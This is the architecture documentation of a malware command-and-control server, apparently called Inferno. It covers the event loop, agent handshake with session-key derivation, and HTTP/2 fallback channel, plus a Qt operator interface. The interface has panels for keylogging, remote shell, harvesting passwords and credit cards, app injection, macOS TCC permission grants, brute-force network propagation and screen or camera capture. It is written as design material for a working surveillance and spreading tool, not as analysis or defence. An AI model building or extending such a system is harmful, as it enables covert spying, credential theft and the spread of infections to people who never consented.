# Server Architecture

## 1. Concurrency Model

The server operates on a strictly **single-threaded event loop** using POSIX `select()` multiplexing. No `std::thread` or `fork()` is used for client connections.

```
while (m_running) {
    FD_SET(listen_fd, &read_fds);
    FD_SET(each client_fd, &read_fds);

    select(max_fd + 1, &read_fds, nullptr, nullptr, &timeout);  // 1s timeout

    // Accept new connections
    if (FD_ISSET(listen_fd)) { accept + greeting exchange + add to m_clients; }

    // Heartbeat: PING every client every 5 seconds
    if (now - m_last_heartbeat >= 5) {
        for (auto& client : m_clients) client.socket.sendPacket(PING, "");
    }

    // Read from clients with pending data
    for (auto& client : m_clients) {
        if (FD_ISSET(client.fd)) {
            bytes = client.socket.receiveData(raw_chunk, 4096);
            if (bytes <= 0) { emit agentDisconnected; remove client; }
            else { processPacketBuffer(client); }
        }
    }

    // HTTP/2 poll
    m_http2.poll();
}
```

### Key Design Decisions

| Decision | Rationale |
|---|---|
| `select()` over poll/epoll | Cross-platform (Windows, Linux, macOS) without conditional compilation |
| 1-second timeout | Allows responsive shutdown (`m_running` check), heartbeat, and HTTP/2 polling |
| Per-client buffer (`std::vector<uint8_t>`) | TCP is a stream; packets may arrive fragmented. The buffer accumulates raw bytes until a complete packet is deserialized |
| No per-client PONG timeout | The server relies on TCP keepalive (30s idle + 10s interval) to detect dead peers. A 5-second PING is sent but PONG loss is not tracked independently |

---

## 2. Connection Lifecycle

### 2.1 TCP Accept

```cpp
if (FD_ISSET(m_listen_socket.getFd(), &read_fds)) {
    auto new_socket = m_listen_socket.acceptNode();
    if (new_socket.has_value()) {
        // 1. Generate 64 random bytes greeting
        uint8_t greeting[CryptoContext::GREETING_SIZE];
        RAND_bytes(greeting, sizeof(greeting));

        // 2. Send greeting raw
        new_socket->sendRaw(greeting, sizeof(greeting));

        // 3. Derive session key and set on socket
        auto key = CryptoContext::deriveSessionKey(greeting);
        new_socket->setSessionKey(key.data(), key.size());

        // 4. Request system info (first command)
        new_socket->sendPacket(SYS_REQ_INFO, "");

        // 5. Add to client list
        m_clients.push_back({std::move(*new_socket), {}});
    }
}
```

### 2.2 Agent Info (SYS_RES_INFO)

When the agent responds with system info:

```cpp
if (opcode == SYS_REQ_INFO) {
    emit agentConnected(ip, info_string);  // "ID: MAC-XXX | Host: ... | User: ... | OS: ..."
    client.socket.sendPacket(PROC_LIST_REQ, "");
}
```

The `info_string` format is parsed by `MainWindow::onAgentConnected`:

```
ID: <uuid> | Host: <hostname> | User: <username> | OS: <os_string>
```

The UUID is a hardware-derived persistent identifier (e.g., `MAC-<serial>` on macOS). The agent list item is keyed by UUID (`Qt::UserRole + 1`), not IP, so reconnections from the same machine update the existing entry.

### 2.3 Disconnection Detection

A disconnection is detected only when `recv` returns ≤ 0:

```cpp
ssize_t bytes = client.socket.receiveData(raw_chunk, 4096);
if (bytes <= 0) {
    emit agentDisconnected(ip);
    to_remove.push_back(client.socket.getFd());
}
```

With TCP keepalive (30s idle + 10s interval + 8 probes), a hard crash is detected after ~110 seconds on macOS.

### 2.4 Agent Reconnection Handling

The server maintains `m_agentConnectionCount[UUID]` (incremented in `onAgentConnected`, decremented in `onAgentDisconnected`). The agent list item is marked red only when the last TCP connection for that UUID drops, preventing the shim + injected agent scenario from falsely showing the agent as offline.

---

## 3. Packet Processing

### 3.1 Sliding Buffer Deserialization

```cpp
void Server::processPacketBuffer(ClientContext& client) {
    while (true) {
        auto packet_opt = client.socket.receivePacket(client.buffer);
        if (!packet_opt.has_value()) break;

        uint16_t opcode = packet_opt->getOpcode();
        const auto& payload = packet_opt->getPayload();

        // Dispatch by opcode
        handlePacket(opcode, payload, client);

        // Slide buffer
        size_t packet_size = sizeof(PacketHeader) + packet_opt->getWirePayloadSize();
        client.buffer.erase(client.buffer.begin(), client.buffer.begin() + packet_size);
    }
}
```

The `receivePacket` method handles both malleable (session key + counter) and legacy (0xDEADBEEF magic) formats transparently. For TCP clients accepted by the server, the session key is set at accept time, so all subsequent packets use malleable framing.

---

## 4. UI Architecture (`MainWindow`)

### 4.1 Layout

```
┌─────────────────────────────────────────────────────────┐
│ Toolbar: [Title] [Spacer] [Branding Skull]              │
├──────────────┬──────────────────────────────────────────┤
│ Agent List   │ Tab Widget                               │
│              │ ┌──────────────────────────────────────┐ │
│ [127.0.0.1]  │ │ Surveillance & Controls              │ │
│  (DBeaver)   │ │ ┌──────────┐ ┌──────────┐           │ │
│              │ │ │ Telemetry│ │ Keylog   │           │ │
│ [192.168.1.2]│ │ │ Panel    │ │ Panel    │           │ │
│  (shim)      │ │ └──────────┘ └──────────┘           │ │
│              │ ├──────────────────────────────────────┤ │
│              │ │ Intelligence Analysis                │ │
│              │ ├──────────────────────────────────────┤ │
│              │ │ Injection Targets                    │ │
│              │ ├──────────────────────────────────────┤ │
│              │ │ Network Propagation                  │ │
│              │ ├──────────────────────────────────────┤ │
│              │ │ Media Capture                        │ │
│              │ └──────────────────────────────────────┘ │
├──────────────┴──────────────────────────────────────────┤
│ Status Bar                                              │
└─────────────────────────────────────────────────────────┘
```

### 4.2 Agent List

Each agent appears as one item with:
- **UUID key** (`Qt::UserRole + 1`): persistent hardware fingerprint
- **IP** (`Qt::UserRole`): volatile, used for command routing
- **OS icon**: Windows/Linux/macOS based on info string
- **Status**: `🟢 online` or `🔴 offline`

Right-click context menu: Execute Shell, Refresh Processes, Disconnect Agent. Double-click opens the `AgentCardDialog` showing full profile + timestamps.

### 4.3 Panels

| Panel | File | Function |
|---|---|---|
| `TelemetryPanel` | `ui/components/TelemetryPanel.cpp` | Shell command output, process list display, history loading |
| `KeylogPanel` | `ui/components/KeylogPanel.cpp` | Keystroke stream, search/filter, toggle eye button, load history from DB |
| `IntelligencePanel` | `ui/components/IntelligencePanel.cpp` | Classified findings (emails, phones, credit cards, passwords) with force-scan |
| `InjectionPanel` | `ui/components/InjectionPanel.cpp` | Tier 2 app list, inject button, TCC grant, scan results |
| `PropagationPanel` | `ui/components/PropagationPanel.cpp` | Scan/Brute/Deploy buttons per target, result display |
| `MediaPanel` | `ui/components/MediaPanel.cpp` | Screenshot display, save to loot, camera (Windows only) |

### 4.4 Agent Card Dialog

Double-clicking an agent opens `AgentCardDialog` with:

```
┌──────────────────────────────────┐
│  Intelligence Card: hostname     │
├──────────────────────────────────┤
│  PERSISTENT IDENTITY             │
│  ┌──────────────────────────┐    │
│  │ MAC-GY2K52J5WW           │    │  ← selectable UUID
│  └──────────────────────────┘    │
│  HOSTNAME    macbook-air-de-...  │
│  IP ADDRESS  127.0.0.1          │
│  OS PROFILE  Darwin 24.6.0      │
│  STATUS      🟢 ONLINE           │
│  ────────────────────────────    │
│  FIRST SEEN  2026-07-28 07:34   │
│  LAST SEEN   2026-07-28 07:34   │
│  [                        ]     │
│  [       CLOSE PROFILE    ]     │
└──────────────────────────────────┘
```

### 4.5 Keylogger Activation Flow

```
User clicks eye icon (KeylogPanel)
  → emits keylogToggled(bool active)
  → MainWindow::toggleKeylogState(active)
    → m_server->toggleKeylogger(ip, active)
      → sends KEYLOG_START or KEYLOG_STOP
    → adds/removes IP from m_activeKeylogIps
    → starts/stops m_keylogPollTimer (1500ms interval)

Timer fires:
  → MainWindow::pollKeylogger()
    → for each ip in m_activeKeylogIps:
      → m_server->requestKeylogDump(ip)
        → sends KEYLOG_DUMP
```

---

## 5. HTTP/2 Server

When nghttp2 is available (`INFERNO_HAVE_NGHTTP2`), the server additionally listens on `m_http2_port`. HTTP/2 clients are stored separately:

```cpp
struct Http2ClientContext {
    int http2_id;
    bool greeting_sent = false;
    uint8_t session_key[Packet::SESSION_KEY_SIZE];
    bool malleable = false;
    uint64_t send_counter = 0, recv_counter = 0;
    std::vector<uint8_t> buffer;
    std::deque<std::pair<uint16_t, std::string>> pending_commands;
};
```

HTTP/2 specifics:
- Server cannot initiate streams; commands are enqueued and sent on the next client-initiated stream
- Greeting is sent in response to the first data frame from client
- Thread-safe command queue with mutex (`m_h2_mutex`) — commands from UI thread are enqueued, flushed when the next client data arrives

---

## 6. Command Dispatch

Commands are IP-routed. The server tries TCP clients first, then HTTP/2:

```cpp
void Server::sendShellCommand(const QString& ip, const QString& cmd) {
    // Try TCP
    if (!sendToTcpClient(m_clients, ip, CMD_EXEC, payload)) {
        // Fall back to HTTP/2
        sendToH2Client(m_http2_clients, ip, CMD_EXEC, payload);
    }
}
```

The same pattern is used for all commands: `toggleKeylogger`, `requestProcessList`, `sendPropagationCommand`, `sendInjectCommand`, `sendScreenshotCommand`, `sendTccGrantCommand`, `disconnectAgent`.

---

## 7. MainWindow Connections

All signal-slot connections are established in the `MainWindow` constructor:

```cpp
// Server signals → UI slots
connect(m_server, &Server::agentConnected,        this, &MainWindow::onAgentConnected);
connect(m_server, &Server::agentDisconnected,     this, &MainWindow::onAgentDisconnected);
connect(m_server, &Server::shellOutputReceived,   this, &MainWindow::onShellOutputReceived);
connect(m_server, &Server::processListReceived,   this, &MainWindow::onProcessListReceived);
connect(m_server, &Server::keylogReceived,        this, &MainWindow::onKeylogReceived);
connect(m_server, &Server::propagationResultReceived, this, &MainWindow::onPropagationResult);
connect(m_server, &Server::scanResultReceived,    this, &MainWindow::onScanResult);
connect(m_server, &Server::statusMessage,         this, &MainWindow::onStatusMessage);
connect(m_server, &Server::injectResultReceived,  m_injectionPanel, &InjectionPanel::onInjectResult);
connect(m_server, &Server::tccGrantResultReceived,m_injectionPanel, &InjectionPanel::onTccGrantResult);
connect(m_server, &Server::screenshotReceived,    m_mediaPanel, &MediaPanel::displayScreenshot);

// Panel actions → server
connect(m_telemetryPanel, &TelemetryPanel::shellRequested,     this, &MainWindow::executeShellCommand);
connect(m_telemetryPanel, &TelemetryPanel::processesRequested, this, &MainWindow::requestProcessList);
connect(m_keylogPanel,    &KeylogPanel::keylogToggled,         this, &MainWindow::toggleKeylogState);
connect(m_injectionPanel, &InjectionPanel::injectRequested,    ...sendInjectCommand...);
connect(m_injectionPanel, &InjectionPanel::tccGrantRequested,  ...sendTccGrantCommand...);
connect(m_propagationPanel, &PropagationPanel::scanRequested,  ...sendPropagationCommand...);
connect(m_propagationPanel, &PropagationPanel::bruteRequested, ...sendPropagationCommand...);
connect(m_propagationPanel, &PropagationPanel::deployRequested,...sendPropagationCommand...);
connect(m_mediaPanel, &MediaPanel::screenshotRequested,        ...sendScreenshotCommand...);
```
